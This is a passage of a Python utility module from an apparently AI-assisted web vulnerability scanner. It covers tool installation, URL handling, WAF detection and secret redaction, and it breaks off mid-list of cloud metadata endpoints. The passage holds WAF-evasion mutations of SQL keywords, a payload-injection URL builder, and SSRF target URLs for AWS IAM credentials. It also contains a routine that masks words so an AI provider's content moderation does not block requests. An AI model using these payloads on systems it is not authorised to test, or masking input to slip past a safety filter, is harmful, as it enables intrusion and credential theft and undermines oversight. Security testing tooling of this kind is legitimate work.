      - auto_install=False → 只提示手动 setup --download-thirdparty

    返回: (ok_count, fail_count)
    """
    from vulnclaw.config.settings import settings as _st

    auto = _st.tool_auto_install if auto_install is None else auto_install
    missing = plan_tool_install()
    if not missing:
        return 0, 0
    names = ", ".join(t["name"] for t in missing)
    logger.info(f"🛠️ [工具体检] 缺失 {len(missing)} 个第三方工具: {names}")
    if not auto:
        logger.info(
            "🛠️ [工具体检] TOOL_AUTO_INSTALL=false，跳过自动安装；可手动: "
            "python scan.py setup --download-thirdparty"
        )
        return 0, len(missing)
    if not _github_reachable() and not _mirror_reachable():
        logger.warning(
            "🛠️ [工具体检] GitHub 直连与镜像均不可达，跳过自动安装（扫描继续，可稍后手动补齐）"
        )
        return 0, len(missing)
    try:
        ok, fail = download_thirdparty_tools(only_missing=True, update_nuclei_templates=False)
        logger.info(f"🛠️ [工具体检] 自动安装完成: 成功 {ok} / 失败 {fail}（失败项自动降级）")
        return ok, fail
    except Exception as e:  # noqa: BLE001
        logger.warning(f"🛠️ [工具体检] 自动安装异常（忽略，继续扫描）: {e}")
        return 0, len(missing)


def download_thirdparty_tools(
    only_missing: bool = True,
    update_nuclei_templates: bool = True,
) -> tuple[int, int]:
    """
    下载/补齐 thirdparty/ 下的二进制工具。

    参数:
        only_missing: True = 只下缺失的；False = 强制重下（升级版本用）
        update_nuclei_templates: 下完 nuclei 后是否跑 `nuclei -update-templates`

    返回: (ok_count, fail_count)
    """
    import subprocess
    import tempfile

    third_dir = Path(settings.thirdparty_dir)
    third_dir.mkdir(parents=True, exist_ok=True)
    os_key = _tp_os_key()

    ok = 0
    fail = 0

    print("=" * 68)
    print(f"📦 VULNCLAW 第三方工具自动下载（平台={os_key}/{_tp_arch_suffix()}）")
    print(f"   目标目录: {third_dir}")
    print(f"   模式: {'只补齐缺失项' if only_missing else '全部重新下载（版本强制对齐）'}")
    print("=" * 68)

    with tempfile.TemporaryDirectory(prefix="vulnclaw_setup_") as tmp:
        tmpdir = Path(tmp)
        for tool in THIRDPARTY_TOOLS:
            name = tool["name"]
            bin_name = tool["bin"][os_key]
            dest_file = third_dir / bin_name
            if only_missing and dest_file.exists() and dest_file.stat().st_size > 100 * 1024:
                print(f"\n✅ {name:<20s} 已存在，跳过（{dest_file}）")
                ok += 1
                continue

            try:
                url, ext = _tp_release_url(tool)
            except Exception as e:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exceptions must not interrupt the main process
                fail += 1
                print(f"\n❌ {name:<20s} URL 生成失败: {e}")
                continue

            archive_path = tmpdir / f"{name}-{tool['ver']}.{ext}"
            asset_name = url.rsplit("/", 1)[-1]
            print(f"\n⬇️  {name:<20s} v{tool['ver']}  {url}")
            try:
                _tp_download(url, archive_path, f"{name} v{tool['ver']}")
            except Exception as e:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exceptions must not interrupt the main process
                alt = _tp_api_asset_url(tool)
                if not alt:
                    fail += 1
                    print(f"   ❌ 失败: {e}")
                    continue
                alt_ext = "zip" if alt.lower().endswith(".zip") else "tar.gz"
                archive_path = tmpdir / f"{name}-{tool['ver']}.{alt_ext}"
                asset_name = alt.rsplit("/", 1)[-1]
                print(f"   ↻ 固定链接失败（{e}），API 兜底: {asset_name}")
                try:
                    _tp_download(alt, archive_path, f"{name} v{tool['ver']}")
                except Exception as e2:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exceptions must not interrupt the main process
                    fail += 1
                    print(f"   ❌ 失败: {e2}")
                    continue
            try:
                cnote = _tp_verify_archive_checksum(archive_path, tool, asset_name=asset_name)
                if cnote:
                    print(f"   ⚠️  {cnote}")
            except ValueError as e:
                fail += 1
                print(f"   ❌ {e}")
                if archive_path.exists():
                    try:
                        archive_path.unlink()
                    except Exception:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exceptions must not interrupt the main process
                        audit_suppressed()
                continue
            try:
                print(f"   ✔ 下载完成 ({archive_path.stat().st_size / 1024 / 1024:.2f} MB)")
                print(f"   🗜  提取 {bin_name} -> {dest_file}")
                _tp_extract(archive_path, tmpdir, bin_name, dest_file)
                ok += 1
                _record_tool_manifest(third_dir, name, tool["ver"], dest_file)
                _TOOL_CACHE.pop(name, None)
            except Exception as e:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exceptions must not interrupt the main process
                fail += 1
                print(f"   ❌ 失败: {e}")
                if archive_path.exists():
                    try:
                        archive_path.unlink()
                    except Exception:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exceptions must not interrupt the main process
                        audit_suppressed()
                continue

    nuclei_bin = third_dir / "nuclei.exe" if os_key == "win" else third_dir / "nuclei"
    if update_nuclei_templates and nuclei_bin.exists():
        print("\n🧬 调用 nuclei -update-templates 拉取最新官方模板（1~3 分钟）…")
        try:
            cp = subprocess.run(
                [str(nuclei_bin), "-update-templates"],
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                text=True,
                timeout=settings.external_tool_timeout,
            )
            tail = "\n".join(cp.stdout.splitlines()[-6:]) if cp.stdout else ""
            if cp.returncode == 0:
                print(f"   ✅ nuclei 模板更新成功\n{tail}")
            else:
                print(f"   ⚠️  nuclei 模板更新非 0 退出（exit={cp.returncode}），可之后手动再跑：\n"
                      f"      {nuclei_bin} -update-templates\n{tail}")
        except Exception as e:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exceptions must not interrupt the main process
            print(f"   ⚠️  nuclei -update-templates 调用失败（{e}）；请之后手动执行。")

    print("=" * 68)
    print(f"📊 下载完成：成功 {ok} / 失败 {fail}")
    if fail == 0:
        print("✅ 全部就绪。现在可以直接： python scan.py scan -t https://example.com")
    else:
        print("ℹ️  失败项会自动降级；可重跑 setup --download-thirdparty（会只补缺失的，很快）。")
        if not _tp_mirrors():
            print("   国内网络可在 .env 设 TOOL_DOWNLOAD_MIRRORS=https://gh-proxy.com/,https://ghproxy.net/ 启用镜像加速（逗号分隔多个）。")
    print("=" * 68)
    return ok, fail


# Must strictly point to the tool name using the interpreter of the **project venv**.
_INTERPRETER_ALIASES = frozenset({"python", "python3", "py"})


def _interpreter_bin_dir() -> Optional[str]:
    """返回当前解释器所在环境的可执行文件目录，找不到返回 None。

    - venv（Windows）：`<venv>\\Scripts`
    - venv（POSIX）：`<venv>/bin`
    - 非 venv：返回 None（避免把系统全局工具误判成"项目工具已就绪"）

    ⚠️ 必须判 venv —— 否则系统 Python 下会返回 `C:\\Windows\\System32` 之类，
    把无关的系统可执行文件误认为项目依赖已就绪。
    """
    try:
        exe = sys.executable
    except Exception:  # noqa: BLE001 In extreme cases, sys.executable may not be available
        return None
    if not exe:
        return None

    base = os.path.dirname(os.path.abspath(exe))
    if not base or not os.path.isdir(base):
        return None

    venv_markers = (
        os.path.join(os.path.dirname(base), "pyvenv.cfg"),  # <venv>/pyvenv.cfg
        os.path.join(base, "pyvenv.cfg"),
    )
    is_venv = any(os.path.exists(m) for m in venv_markers)
    if not is_venv and os.path.basename(base) not in ("Scripts", "bin"):
        return None
    return base


def get_tool_path(tool_name: str) -> Optional[str]:
    """解析工具的可执行文件路径。查找优先级：

    1. **解释器类工具**（`python`/`python3`/`py`）→ 项目 venv 自带解释器
       （必须先于 PATH，否则会命中另一个 Python 环境）；
    2. `PATH`（尊重用户显式指定）；
    3. **项目 venv 的 `Scripts`/`bin`**（2026-10-06 补齐，见下）；
    4. `thirdparty/`（含别名与目录型分发）。

    2026-10-06 P0 闭环：原实现只有 ①②④，**完全不查 venv**，
    导致 `pip install` 装进 venv 的工具全部不可见。实测
    `venv/Scripts/semgrep.exe` 存在而 `get_tool_path('semgrep')` 返回 None
    ⇒ SAST 能力恒为 0（且日志打 ✅，属"✅ 型静默失能"）。
    同型受害者：pip-audit / ruff / mypy / pytest 等**凡是 pip 装的**。
    """
    global _TOOL_CACHE_STAMP
    _stamp = tool_env_fingerprint()
    if _stamp != _TOOL_CACHE_STAMP:
        if _TOOL_CACHE_STAMP is not None:
            logger.debug(
                f"🔄 工具目录已变化（{_TOOL_CACHE_STAMP} → {_stamp}），工具路径缓存失效"
            )
        _TOOL_CACHE.clear()
        _TOLD_MISSING.clear()
        _TOOL_CACHE_STAMP = _stamp
    if tool_name in _TOOL_CACHE:
        return _TOOL_CACHE[tool_name]

    scripts_dir = _interpreter_bin_dir()

    if tool_name.lower() in _INTERPRETER_ALIASES and scripts_dir:
        for nm in ("python.exe", "python"):
            c0 = os.path.join(scripts_dir, nm)
            if os.path.exists(c0):
                _TOOL_CACHE[tool_name] = c0
                return c0

    # ② PATH
    path = shutil.which(tool_name)
    if path:
        _TOOL_CACHE[tool_name] = path
        return path

    # ②.5 已知安装目录探测（2026-12-06）：foundryup 等自带安装器的工具装在
    # 用户主目录的固定位置且不进 PATH（DSH job / 服务进程 PATH 与交互 shell
    # 不同 ⇒ shutil.which 恒 None ⇒ "✅ 型静默失能"重演，见 2026-10-06 P0）。
    # fail-closed：目录/可执行不存在就继续往下走，不伪造命中。
    _known_install_dirs = (
        os.path.join(os.path.expanduser("~"), ".foundry", "bin"),  # foundryup
    )
    for _kd in _known_install_dirs:
        for ext in (".exe", ".cmd", ".bat", ""):
            _kc = os.path.join(_kd, tool_name + ext)
            if os.path.exists(_kc):
                _TOOL_CACHE[tool_name] = _kc
                return _kc

    if scripts_dir:
        for ext in (".exe", ".cmd", ".bat", ""):
            cand = os.path.join(scripts_dir, tool_name + ext)
            if os.path.exists(cand):
                _TOOL_CACHE[tool_name] = cand
                return cand

    _tool_aliases = {
        "sqlmapapi": os.path.join("sqlmap", "sqlmapapi.py"),
        # Must use alias table; otherwise, tool_available is always False and calls run silently.
        "ysoserial": "ysoserial.bat",
        "zap": "zap-cli.bat",
        # 2026-11-26 P2 数据面旁路：promptfoo 为 npm 局部安装（thirdparty/promptfoo/），
        # wrapper 是 <dir>/<name>.bat 形态——目录型分发候选只认 .py/.exe/裸名，
        # .bat 必须走别名表（sqlmapapi 子目录先例同构），否则 tool_available 恒 False
        # ⇒ 调用静默空转（2026-09-11 declared-not-wired 同型事故）。
        "promptfoo": os.path.join("promptfoo", "promptfoo.bat"),
    }
    _alias_path = _tool_aliases.get(tool_name)
    if _alias_path:
        _ap = os.path.join(settings.thirdparty_dir, _alias_path)
        if os.path.exists(_ap):
            _TOOL_CACHE[tool_name] = _ap
            return _ap

    third = os.path.join(settings.thirdparty_dir, tool_name)
    if os.path.isdir(third):
        for cand in (
            os.path.join(third, tool_name + ".py"),
            os.path.join(third, tool_name + ".exe"),
            os.path.join(third, tool_name),
        ):
            if os.path.exists(cand):
                _TOOL_CACHE[tool_name] = cand
                return cand
    elif os.path.exists(third):
        _TOOL_CACHE[tool_name] = third
        return third

    if os.name == 'nt':
        third_exe = third + '.exe'
        if os.path.exists(third_exe):
            _TOOL_CACHE[tool_name] = third_exe
            return third_exe

    _TOOL_CACHE[tool_name] = None
    if tool_name not in _TOLD_MISSING:
        _TOLD_MISSING.add(tool_name)
        logger.info(
            f"💡 工具 '{tool_name}' 未在系统 PATH 或 thirdparty/ 中找到。"
            f"如需补齐，运行：{THIRDPARTY_SETUP_HINT}"
        )
    return None


def tool_exists(name: str) -> bool:
    return get_tool_path(name) is not None


# ============================================================
# ============================================================
def resolve_hostnames(domains: List[str]) -> Dict[str, List[str]]:
    result = {}
    for domain in domains:
        try:
            ips = socket.gethostbyname_ex(domain)[2]
            result[domain] = ips
        except socket.gaierror:
            result[domain] = []
        except Exception as e:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exception must not interrupt the main process.
            logger.debug(f"解析 {domain} 失败: {e}")
            result[domain] = []
    return result


def detect_waf(headers: Dict, body: str) -> Optional[str]:
    """检测 WAF（**委托到唯一实现**，不在此维护第二份签名表）。

    ⚠️ 2026-11-02 审计修正：本函数与 `engines/base.py::BaseEngine._detect_waf_sync`
    曾经是**两套并存的 WAF 签名表**，且两处行为不一致：

      · 本函数签名是 `(headers, body)` —— 方向是对的（吃 headers），
        但全仓**0 个调用点** ⇒ 纯死代码；
      · `base.py` 那份签名是 `(resp_text)` —— 不吃 headers，
        而签名表里有一批条目**本身就是响应头名**（`cf-ray` / `X-Sucuri-ID` /
        `X-Iinfo` …）⇒ 那些头名永远匹配不到正文 ⇒ Sucuri/Imperva/Akamai
        这批"只靠响应头自报家门"的 WAF 全部漏检。

    处置：**不删本函数、也不给它硬找调用点**，而是让它委托到 `base.py` 的
    唯一实现。理由：
      ① 删除会让下游 fork / 插件 / 测试里潜在的调用方直接 ImportError；
      ② 给死代码硬塞调用点等于为了"消除死代码告警"而制造一条并不需要的链路；
      ③ 委托 = 一个实现 + 一个薄包装，签名表只维护一份（这才是"声明≠接线"的正确修法）。

    注意：本函数是**同步**的（历史签名），而 `base.py` 的实现是 async —— 所以不能
    直接 await。这里复用它的**同步内核** `_detect_waf_sync`（那才是真正做匹配的部分）。
    """
    try:
        from vulnclaw.engines.base import BaseEngine

        # The first version of the actual implementation was like this ⇒ Delegation always fails, silently returns None (another 'looking at it but no one is actually working').
        #
        import types as _types

        _self_stub = _types.SimpleNamespace()
        return BaseEngine._detect_waf_sync(_self_stub, str(body or ""), headers=headers)
    except Exception:  # noqa: BLE001 - Return None conservatively on delegation failure (do not forge WAF conclusions).
        audit_suppressed()
        return None

def generate_mutated_requests(
    original_data: Union[str, Dict, List],
    mutation_type: str = "all",
    max_mutations: int = 10
) -> List[Union[str, Dict, List]]:
    if not original_data:
        return []

    mutations = []

    if isinstance(original_data, str):
        if mutation_type in ("all", "case"):
            mutated = original_data.swapcase()
            if mutated != original_data:
                mutations.append(mutated)

        if mutation_type in ("all", "encoding"):
            encoded = urllib.parse.quote(original_data, safe='')
            if encoded != original_data:
                mutations.append(encoded)
            double_encoded = urllib.parse.quote(encoded, safe='')
            if double_encoded != encoded:
                mutations.append(double_encoded)
            sql_keywords = ["SELECT", "UNION", "OR", "AND", "FROM", "WHERE", "ORDER", "GROUP", "BY", "HAVING"]
            for kw in sql_keywords:
                if kw in original_data.upper():
                    mutated = original_data.replace(kw, kw + kw)
                    if mutated != original_data:
                        mutations.append(mutated)
                    mixed = ''.join(c.upper() if i % 2 == 0 else c.lower() for i, c in enumerate(kw))
                    if mixed != kw:
                        mutated = original_data.replace(kw, mixed)
                        mutations.append(mutated)

    elif isinstance(original_data, dict):
        if mutation_type in ("all", "encoding"):
            mutated = original_data.copy()
            mutated["_test"] = "1"
            mutations.append(mutated)

        for key, value in original_data.items():
            if isinstance(value, str):
                for mutated_value in generate_mutated_requests(value, mutation_type, 3)[:3]:
                    mutated = original_data.copy()
                    mutated[key] = mutated_value
                    mutations.append(mutated)

    elif isinstance(original_data, list):
        for i, item in enumerate(original_data):
            if isinstance(item, (str, dict)):
                for mutated_item in generate_mutated_requests(item, mutation_type, 3)[:3]:
                    mutated = list(original_data)
                    mutated[i] = mutated_item
                    mutations.append(mutated)

    unique_mutations = []
    seen = set()
    for m in mutations:
        m_str = str(m)
        if m_str not in seen:
            seen.add(m_str)
            unique_mutations.append(m)
            if len(unique_mutations) >= max_mutations:
                break

    if not unique_mutations:
        return [original_data]

    return unique_mutations


def ensure_scheme(url: str, default_scheme: str = "https") -> str:
    """给缺 scheme 的 URL 补默认 scheme（audible.com -> https://audible.com）。
    已带 scheme 的原样返回。修复无协议 URL 导致请求/复现命令失败的问题。
    """
    if not url:
        return url
    if "://" in url:
        return url
    return f"{default_scheme}://{url.lstrip('/')}"


def normalize_target_url(raw: str, default_scheme: str = "https") -> str:
    """把用户输入的目标归一化成可请求的绝对 URL（幂等：重复调用结果不变）。

    容忍常见粘贴形态：包裹字符（反引号/引号/书名号/括号）、任意空白、`HTTP://Host/`、
    `http:/host`、`http:host`、`//host`、完全无前缀的 `host`、`host:8080`、`ftp://host`
    （非 http(s) 协议降级为 default_scheme 并告警）。
    scheme 与 host 统一小写（host 大小写不敏感；避免 E5 白名单因大小写差异静默误拦），
    path/query/fragment 大小写保持原样。无法解析为合法目标时抛 ValueError。
    """
    if raw is None or not str(raw).strip():
        raise ValueError("目标为空")
    s = re.sub(r"\s+", "", str(raw))
    s = s.strip("`'\"<>()[],;")
    if not s:
        raise ValueError("目标为空（仅含空白/引号/反引号）")
    m = re.match(r"^([A-Za-z][A-Za-z0-9+.\-]*):/*", s)
    # Note: `host.com:8080` will match the scheme position of the regex above, but the real scheme does not contain '.'.
    if m and "." not in m.group(1):
        scheme = m.group(1).lower()
        rest = s[m.end():]
        if scheme not in ("http", "https", "redis"):
            logger.warning(f"⚠️ 目标协议 {scheme}:// 非 http(s)，已按 {default_scheme} 处理: {raw}")
            scheme = default_scheme
    elif s.startswith("//"):
        scheme, rest = default_scheme, s.lstrip("/")
    else:
        scheme, rest = default_scheme, s
    rest = rest.lstrip("/")
    if not rest:
        raise ValueError(f"目标缺少主机名: {raw}")
    parsed = urllib.parse.urlparse(f"{scheme}://{rest}")
    host = parsed.hostname or ""
    if not host:
        raise ValueError(f"目标主机名无法解析: {raw}")
    try:
        parsed.port
    except ValueError as exc:
        raise ValueError(f"目标端口非法: {raw}") from exc
    if re.search(r"[^a-z0-9._\-\[\]:]", host):
        raise ValueError(f"目标主机名含非法字符: {raw}")
    netloc = parsed.netloc
    if "@" in netloc:
        userinfo, _, hostport = netloc.rpartition("@")
        netloc = f"{userinfo}@{hostport.lower()}"
    else:
        netloc = netloc.lower()
    return urllib.parse.urlunparse(
        (scheme, netloc, parsed.path, parsed.params, parsed.query, parsed.fragment)
    )


def restore_original_url(url: str, param: str = '', payload: str = '') -> str:
    """把"注入后的 URL"还原成原始端点（``finding["url"]`` 的统一契约）。

    见 docs/records/incidents/2026-09-20-finding-url-payload-contamination.md —— 不少引擎把**拼好载荷的 URL** 直接写进 ``finding["url"]``，下游（候选池 / 验证层 / 复现命令 / 去重键）拿到后再拼一次就产生 ``...?login_email=*?login_email=*`` 畸形 URL；畸形请求的客户端解析失败文本又可能被误当"服务端错误回显"。

    规则（保守：结构对不上就原样返回，绝不猜测业务参数）：
      1. query 段里再出现 ``?`` ⇒ 只保留第一个 ``?`` 之前的部分；
      2. 给了 ``param``+``payload`` 且 query 中存在该键值对（原文 / 百分号编码等价）
         ⇒ 删除该对；``payload`` 为空时不做键值对删除（避免误删业务参数）；
      3. 清洗后 query 为空 ⇒ 去掉 ``?``；无法解析的输入原样返回。
    """
    raw = str(url or "").strip()
    if not raw:
        return raw
    from urllib.parse import urlsplit, urlunsplit, unquote, unquote_plus
    try:
        scheme, netloc, path, query, fragment = urlsplit(raw)
    except ValueError:
        return raw
    if not query:
        return raw
    if "?" in query:
        query = query.split("?", 1)[0]
    pairs = [seg for seg in query.split("&") if seg]
    if param and payload:
        pl = {str(payload), unquote(str(payload)), unquote_plus(str(payload))}
        kept = []
        for seg in pairs:
            k, _, v = seg.partition("=")
            if unquote(k) == str(param) and ({unquote(v), unquote_plus(v)} & pl):
                continue
            kept.append(seg)
        pairs = kept
    return urlunsplit((scheme, netloc, path, "&".join(pairs), fragment))


def build_attack_url(base_url: str, param: str, payload: str, original_query: str = '') -> str:
    from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
    base_url = ensure_scheme(base_url, "https")  # Complete the scheme to avoid request failure due to protocol-less URL.
    parsed = urlparse(base_url)
    # Retain only the query before the first "?" in `...?login_email=*?login_email=*`.
    # Malformed URLs can directly trigger client parsing failure, and the failure text may be mistakenly considered as 'server error features'.
    _q = parsed.query
    if "?" in _q:
        _q = _q.split("?", 1)[0]
    qs = parse_qs(_q) if _q else {}
    if original_query and not qs:
        qs = parse_qs(original_query)
    qs[param] = [payload]
    new_query = urlencode(qs, doseq=True)
    return urlunparse((parsed.scheme, parsed.netloc, parsed.path, parsed.params, new_query, parsed.fragment))




def urlencode_payload(payload: str) -> str:
    return urllib.parse.quote(payload, safe='')


# ============================================================
# Platform self-protection: credentials desensitization (security audit - plaintext credentials must not appear in logs/export).
# ============================================================
REDACT_MASK = "***REDACTED***"

_REDACT_RULES: Tuple[Tuple[re.Pattern, str], ...] = (
    # Authorization: Bearer/Basic <cred>
    (re.compile(r"(?i)\b(authorization\s*[:=]\s*)(?:bearer|basic)\s+[A-Za-z0-9\-._~+/=]{4,}"),
     r"\1" + REDACT_MASK),
    (re.compile(r"(?i)\b(set-?cookie\s*:\s*)([^\r\n]+)"), r"\1" + REDACT_MASK),
    (re.compile(r"(?i)\b(api[_-]?key|access[_-]?token|refresh[_-]?token|auth[_-]?token|"
                r"secret[_-]?key|client[_-]?secret|password|passwd|pwd)(\s*[:=]\s*)"
                r"[\"']?([^\s\"'&,;]{4,})"), r"\1\2" + REDACT_MASK),
    # ⚠️ Do not add length limit to `[\s\S]*?`! Test on 2026-10-03: added `{0,8192}` limit.
    (re.compile(r"-----BEGIN [A-Z ]*PRIVATE KEY-----[\s\S]*?-----END [A-Z ]*PRIVATE KEY-----"),
     REDACT_MASK),
)


def redact_secrets(text, mask: str = REDACT_MASK) -> str:
    """把文本中的明文凭据替换为掩码（日志/导出前调用）。

    覆盖：Authorization(Bearer/Basic)、Set-Cookie、api_key/secret/password/token
    等 key=value 形态、PEM 私钥块。
    **fail-open**：非字符串按 str() 处理、异常返回原文——脱敏失败绝不能吞掉日志内容。
    """
    try:
        if not isinstance(text, str):
            return "" if text is None else str(text)
        if not text:
            return text
        out = text
        for pat, repl in _REDACT_RULES:
            out = pat.sub(repl, out)
        return out
    except Exception:  # noqa: BLE001 - If desensitization fails, pass through unchanged.
        return text if isinstance(text, str) else ""


# ============================================================
# ============================================================
# ⇒ AI batch call failure, corresponding engine downgraded to 'retain rule result' ⇒ AI confirmation rate decreases (no false positives but less confirmation).
# Apply **equal-length masking** to words matched by the vocabulary: retain length/position, AI can still judge 'there is content here but it is obscured',
# `../etc/passwd` is retained as is) - only reduce components that are 'irrelevant to detection and may trigger audit'.
_PROVIDER_FILTER_TERMS = (
    "porn", "porno", "xxx", "nsfw", "nude", "nudes", "naked", "escort",
    "camgirl", "webcam", "hardcore", "hentai", "milf", "adult",
    "analvids", "pornbox", "pornworld", "ddfcash", "ddfcontent", "chaturbate",
)


def _provider_filter_regex(extra_terms=None):
    """构造敏感词正则（长词优先、大小写不敏感、**子串匹配**）；无词返回 None。

    刻意用子串而非词边界：**掩错无害，漏掩致命** —— 一旦被内容审核拦下，该批 AI 调用
    整体失败（引擎降级为"保留规则结果"）。所以宁可把 `pornhub` 这类变体一并掩掉。
    """
    terms = list(_PROVIDER_FILTER_TERMS)
    for t in (extra_terms or []):
        t = str(t or "").strip()
        if len(t) >= 3:
            terms.append(t)
    if not terms:
        return None
    uniq = sorted({t.lower() for t in terms}, key=len, reverse=True)
    return re.compile("|".join(re.escape(t) for t in uniq), re.IGNORECASE)


def scrub_provider_terms(text, extra_terms=None) -> Tuple[str, int]:
    """把供应商审核敏感词做**等长掩码**，返回 ``(处理后文本, 命中次数)``。

    等长（`*` × 词长）而不是删除：保留长度与相对位置，AI 仍能看出"这里原本有内容但被
    遮蔽"，避免把上下文抹平造成误判。fail-open：任何异常都返回原文，绝不吞掉 prompt。
    """
    try:
        if not isinstance(text, str) or not text:
            return text, 0
        pat = _provider_filter_regex(extra_terms)
        if pat is None:
            return text, 0
        hits = 0

        def _mask(m):
            nonlocal hits
            hits += 1
            return "*" * len(m.group(0))

        return pat.sub(_mask, text), hits
    except Exception:  # noqa: BLE001 - If desensitization fails, pass through unchanged.
        return text, 0


def limit_response_size(text: str, max_len: int = 2000) -> str:
    if not text:
        return ""
    if len(text) <= max_len:
        return text
    half = max_len // 2
    return text[:half] + "\n...[响应已截断]...\n" + text[-half:]


def cap(seq, limit: int):
    """按上限截断序列；limit<=0 表示不限制（最强模式默认）。"""
    _lst = list(seq)
    if not limit or limit <= 0:
        return _lst
    return _lst[:limit]


# ============================================================
# ============================================================
_SANE_PARAM_RE = re.compile(r"^[A-Za-z_][A-Za-z0-9_\-\.]{0,63}$")
_BAD_PARAM_CHARS = ("<", ">", "%", "{", "}", "$", ";", " ", "\t", "\n", '"', "'", "\\",
                    "(", ")", "[", "]", "+", "*", "?", "/", "=", "&", "|", "^", "!", "#")


def normalize_param_name(name) -> str:
    """返回**可直接使用**的参数名；不合法返回 ""（交由调用方丢弃）。

    真实请求参数 = 字母/`_` 开头、只含字母数字与 `_ - .`、长度 1~64。
    实测反例（一轮队列里出现，各占一个任务 × 90s 超时 ⇒ 白烧且必误报）：
      · `<%- year %>` / `{{ name }}` / `${x}` —— EJS / Handlebars 模板片段
      · `amp;flowEntry`、`amp;o2v` —— HTML 实体 `&amp;` **未解码**就按 `&` 切分
      · 含空格 / 括号 / 引号的碎片
    `amp;` 按"实体残留"**修复**（剥掉前缀）而不是丢弃 —— 原样放行毫无意义
    （注入 `amp;flowEntry=payload` 不是真实参数），修复后 `flowEntry` 才是可用名。
    """
    if not isinstance(name, str):
        return ""
    n = (name or "").strip()
    if not n:
        return ""
    if n.lower().startswith("amp;"):
        n = n[4:].strip()
    if not n or any(c in n for c in _BAD_PARAM_CHARS):
        return ""
    return n if _SANE_PARAM_RE.match(n) else ""


_TEMPLATE_MARKERS = ("<%", "%>", "{{", "}}", "${")


def looks_like_template_url(url: str) -> bool:
    """URL 是否含前端模板占位符（EJS `<%= %>` / Handlebars `{{}}` / JS 模板 `${}`）。

    实测（2026-09-22 一轮）：`js_endpoints` 里混入
    `https://www.pornbox.com/application/videos/<%- id %>` 这类**模板 URL**，
    真机请求直接 `400`（浪费目标请求 + 占满 90s 超时 + 必然误报）。
    """
    u = str(url or "")
    return any(m in u for m in _TEMPLATE_MARKERS)


def is_sane_param_name(name) -> bool:
    """参数名卫生闸门（判据见 `normalize_param_name`）。"""
    return bool(normalize_param_name(name))


def endpoint_key(url: str) -> str:
    """端点级归一化键：scheme/host 小写、去 fragment/query/尾部 '/'、去默认端口。

    用于**同一端点的跨来源去重**（js_endpoints 与 crawled_endpoints 常含同一 URL，SPA 典型）。
    刻意不复用 `normalize_target_url` —— 那个是"目标入口"语义（补 scheme、做校验），
    会改 URL 形态，不适合做端点相等比较。解析失败（无 scheme/host 或端口非法）返回 ""；
    调用方须把 "" 视为"不可归一"，不得用 "" 参与去重。
    """
    try:
        from urllib.parse import urlparse

        _p = urlparse(str(url or "").strip())
        _scheme = (_p.scheme or "").lower()
        _host = (_p.hostname or "").lower()
        if not _scheme or not _host:
            return ""
        _port = _p.port
        if _port is None or (_scheme == "http" and _port == 80) or (
            _scheme == "https" and _port == 443
        ):
            _netloc = _host
        else:
            _netloc = f"{_host}:{_port}"
        return f"{_scheme}://{_netloc}{(_p.path or '').rstrip('/')}"
    except Exception:  # noqa: BLE001
        return ""


def endpoint_url(item) -> str:
    """从端点池元素取 URL：`str` 原样返回，字典取 `url`/`endpoint`/`target`，否则 ""。"""
    if isinstance(item, str):
        return item
    if isinstance(item, dict):
        for _k in ("url", "endpoint", "target"):
            _v = item.get(_k)
            if isinstance(_v, str) and _v:
                return _v
    return ""


def _params_of_endpoint(item) -> list:
    """取端点元素的参数名列表：字典优先用其 `params`，否则从 URL query 派生。"""
    if isinstance(item, dict):
        _p = item.get("params")
        if isinstance(_p, (list, tuple, set)):
            _out = [str(x) for x in _p if x]
            if _out:
                return _out
    _u = endpoint_url(item)
    if "?" not in _u:
        return []
    return [p.split("=", 1)[0] for p in _u.split("?", 1)[1].split("&") if "=" in p]


_CALIBRATION_ENDPOINT_SEGMENTS = frozenset({"__baseline__"})


def _is_calibration_endpoint(url) -> bool:
    """URL 的任一路径段命中校准段名即视为校准端点（query/fragment 不参与）。"""
    try:
        _path = urllib.parse.urlsplit(str(url or "")).path or ""
    except ValueError:
        return False
    return any(_seg in _CALIBRATION_ENDPOINT_SEGMENTS for _seg in _path.split("/") if _seg)


def merge_endpoints(existing, new, limit: int = 0) -> list:
    """按 `endpoint_key` 去重**合并**端点池，统一输出 `{"url","params"}` 字典形态。

    合并语义（刻意如此）：`existing` 在前保序（保来源优先级：历史吸收通常先入池），
    同一端点再次出现时**并入参数名集合**而不是丢弃；`limit>0` 时截断至该长度。
    （形参刻意不叫 `cap` —— 会遮蔽模块级 `cap()` 函数，实测已栽一次。）
    """
    _out: list = []
    _idx: dict = {}
    for _src in (existing or [], new or []):
        for _it in _src:
            _u = endpoint_url(_it)
            if not _u:
                continue
            # Real device requests directly 400 ⇒ Burned requests and 90s timeout). Criteria see looks_like_template_url.
            if looks_like_template_url(_u):
                continue
            if _is_calibration_endpoint(_u):
                continue
            _k = endpoint_key(_u) or _u
            _ps = _params_of_endpoint(_it)
            _hit = _idx.get(_k)
            if _hit is None:
                _idx[_k] = len(_out)
                _out.append({"url": _u, "params": list(dict.fromkeys(_ps))})
                continue
            _merged = list(dict.fromkeys(list(_out[_hit].get("params") or []) + _ps))
            _out[_hit]["params"] = _merged
            if "?" in _u and "?" not in str(_out[_hit].get("url") or ""):
                _out[_hit]["url"] = _u
    return cap(_out, limit)


# ============================================================
# ============================================================
# Convergence background: SSRF engine / cloud container exposure engine / business logic engine each have hardcoded 169.254.169.254.
# Consumer (must synchronize verification when changed, see tests/test_ssrf_metadata_endpoints.py):
# - http://169.254.169.254/latest/api/token: AWS IMDSv2 token endpoint, hardcoded in
# tests/test_ssrf_metadata_endpoints.py Guardian
#
# `fd00:ec2::254`) This is not repetition, it's role division — the Guardian test checks the union of both.
# Overlaps sandbox rejection set, and when an extension item enters this list, it must be removed from the extension set simultaneously.
#
CLOUD_METADATA_ENDPOINTS = (
    ("http://169.254.169.254/latest/meta-data/", "AWS EC2 元数据"),
    ("http://169.254.169.254/latest/meta-data/iam/security-credentials/", "AWS IAM 凭证"),
    ("http://169.254.169.254/latest/meta-data/identity-credentials/ec2/security-credentials/", "AWS EC2 凭证"),
    ("http://169.254.169.254/latest/meta-data/user-data/", "AWS 用户数据"),
